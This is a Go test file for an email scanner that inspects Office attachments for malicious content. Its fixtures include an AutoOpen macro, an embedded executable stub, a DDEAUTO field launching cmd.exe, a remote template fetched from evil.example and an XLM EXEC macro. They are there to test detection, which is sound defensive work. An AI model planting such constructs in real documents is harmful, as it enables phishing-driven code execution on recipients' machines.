package scanners

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"strings"
	"testing"

	"github.com/izm1chael/mailhook/pipeline"
)

func oleTestUTF16LE(b *bytes.Buffer, s string) {
	for _, r := range s {
		_ = binary.Write(b, binary.LittleEndian, uint16(r))
	}
}

// oleTestCompound builds a minimal OLE-like blob: magic, a padded header,
// UTF-16LE stream names and arbitrary stream content.
func oleTestCompound(streamNames []string, content string) []byte {
	var b bytes.Buffer
	b.Write(oleCompoundMagic)
	if pad := 512 - b.Len(); pad > 0 {
		b.Write(make([]byte, pad))
	}
	for _, name := range streamNames {
		oleTestUTF16LE(&b, name)
	}
	b.WriteString(content)
	return b.Bytes()
}

// oleTestPE builds the smallest buffer that passes the MZ/PE validation.
func oleTestPE() []byte {
	pe := make([]byte, 0x100)
	copy(pe, "MZ")
	binary.LittleEndian.PutUint32(pe[0x3c:], 0x80)
	copy(pe[0x80:], "PE\x00\x00")
	return pe
}

func oleTestZip(t *testing.T, files map[string]string) []byte {
	t.Helper()
	var b bytes.Buffer
	zw := zip.NewWriter(&b)
	for name, body := range files {
		w, err := zw.Create(name)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return b.Bytes()
}

func oleTestScan(t *testing.T, s *OLEInspect, filename string, raw []byte) (pipeline.ScanResult, []OLEFinding) {
	t.Helper()
	r := s.Scan(context.Background(), &pipeline.Email{
		Attachments: []pipeline.Attachment{{
			Filename:    filename,
			Extension:   ".doc",
			ContentType: "application/msword",
			Raw:         raw,
		}},
	})
	var findings []OLEFinding
	if len(r.Matches) > 0 {
		if err := json.Unmarshal(r.Matches, &findings); err != nil {
			t.Fatalf("matches are not []OLEFinding: %v (%s)", err, r.Matches)
		}
	}
	return r, findings
}

func oleTestHasToken(findings []OLEFinding, token string) bool {
	for _, f := range findings {
		if f.Token == token {
			return true
		}
	}
	return false
}

func TestOLEInspectCompoundMacroAutoExecAndPE(t *testing.T) {
	raw := oleTestCompound([]string{"VBA", "_VBA_PROJECT"}, "AutoOpen"+string(oleTestPE()))
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.doc", raw)
	if r.Verdict != "malicious" || r.Score < 90 {
		t.Fatalf("verdict = %q score = %v, want malicious 90", r.Verdict, r.Score)
	}
	for _, token := range []string{"ole_macro", "ole_autoexec", "ole_embedded_executable"} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("missing token %q in %+v", token, findings)
		}
	}
}

func TestOLEInspectCompoundClean(t *testing.T) {
	raw := oleTestCompound([]string{"WordDocument", "1Table"}, "ordinary document text")
	r, findings := oleTestScan(t, NewOLEInspect(), "clean.doc", raw)
	if r.Verdict != "clean" || len(findings) != 0 {
		t.Fatalf("verdict = %q findings = %+v, want clean", r.Verdict, findings)
	}
}

func TestOLEInspectOOXMLMacroAutoExecDDEAndExternalLink(t *testing.T) {
	raw := oleTestZip(t, map[string]string{
		"[Content_Types].xml":          `<?xml version="1.0"?><Types/>`,
		"word/document.xml":            `<w:document><w:fldSimple w:instr=" DDEAUTO c:\\windows\\system32\\cmd.exe &quot;/k calc&quot; "/></w:document>`,
		"word/vbaProject.bin":          "attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\nEnd Sub\r\n",
		"word/_rels/settings.xml.rels": `<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>`,
	})
	r, findings := oleTestScan(t, NewOLEInspect(), "invoice.docm", raw)
	if r.Verdict != "malicious" {
		t.Fatalf("verdict = %q, want malicious (%+v)", r.Verdict, findings)
	}
	for _, token := range []string{"ooxml_macro", "ooxml_autoexec", "dde_field", "ooxml_external_link"} {
		if !oleTestHasToken(findings, token) {
			t.Errorf("missing token %q in %+v", token, findings)
		}
	}
}

func TestOLEInspectOOXMLXLMMacroSheet(t *testing.T) {
	raw := oleTestZip(t, map[string]string{
		"[Content_Types].xml":       `<?xml version="1.0"?><Types/>`,
		"xl/macrosheets/sheet1.xml": `<worksheet><sheetData><row><c><f>EXEC("calc")</f></c></row></sheetData></worksheet>`,
	})
	r, findings := oleTestScan(t, NewOLEInspect(), "book.xlsm", raw)
	if r.Verdict != "suspicious" {
		t.Fatalf("verdict = %q, want suspicious (%+v)", r.Verdict, findings)
	}
	if !oleTestHasToken(findings, "xlm_macro") {
		t.Fatalf("missing xlm_macro in %+v", findings)
	}
}

func TestOLEInspectMalformedInputsDoNotPanic(t *testing.T) {
	s := NewOLEInspect()
	cases := [][]byte{
		nil,
		oleCompoundMagic, // magic only
		append(append([]byte{}, oleCompoundMagic...), []byte("MZ")...), // dangling MZ
		[]byte("PK\x03\x04garbage-not-a-zip"),                          // zip magic, broken package
		oleTestZip(t, map[string]string{"readme.txt": "not an office file"}),
	}
	for i, raw := range cases {
		r, _ := oleTestScan(t, s, "case.doc", raw)
		if r.Scanner != "oleinspect" {
			t.Fatalf("case %d: scanner = %q", i, r.Scanner)
		}
	}
}

func TestOLEInspectDisabled(t *testing.T) {
	s := NewOLEInspect()
	s.SetEnabled(false)
	r, _ := oleTestScan(t, s, "invoice.doc", oleTestCompound([]string{"VBA"}, "AutoOpen"))
	if r.Verdict != "skip" || !strings.Contains(r.Detail, "disabled") {
		t.Fatalf("verdict = %q detail = %q, want skip/disabled", r.Verdict, r.Detail)
	}
}

func TestAttachIndexFoldAcrossChunkBoundary(t *testing.T) {
	const chunk = 1 << 20
	want := chunk - 3
	data := bytes.Repeat([]byte("x"), want)
	data = append(data, []byte("NeEdLe")...)
	if got := attachIndexFold(data, "needle"); got != want {
		t.Fatalf("attachIndexFold = %d, want %d", got, want)
	}
}

func TestAttachIndexUTF16LE(t *testing.T) {
	var b bytes.Buffer
	b.WriteString("noise")
	oleTestUTF16LE(&b, "AutoOpen")
	b.WriteString("tail")
	if got := attachIndexUTF16LE(b.Bytes(), "AutoOpen"); got != len("noise") {
		t.Fatalf("attachIndexUTF16LE = %d, want %d", got, len("noise"))
	}
	if got := attachIndexUTF16LE(b.Bytes(), "Workbook_Open"); got != -1 {
		t.Fatalf("attachIndexUTF16LE(missing) = %d, want -1", got)
	}
}
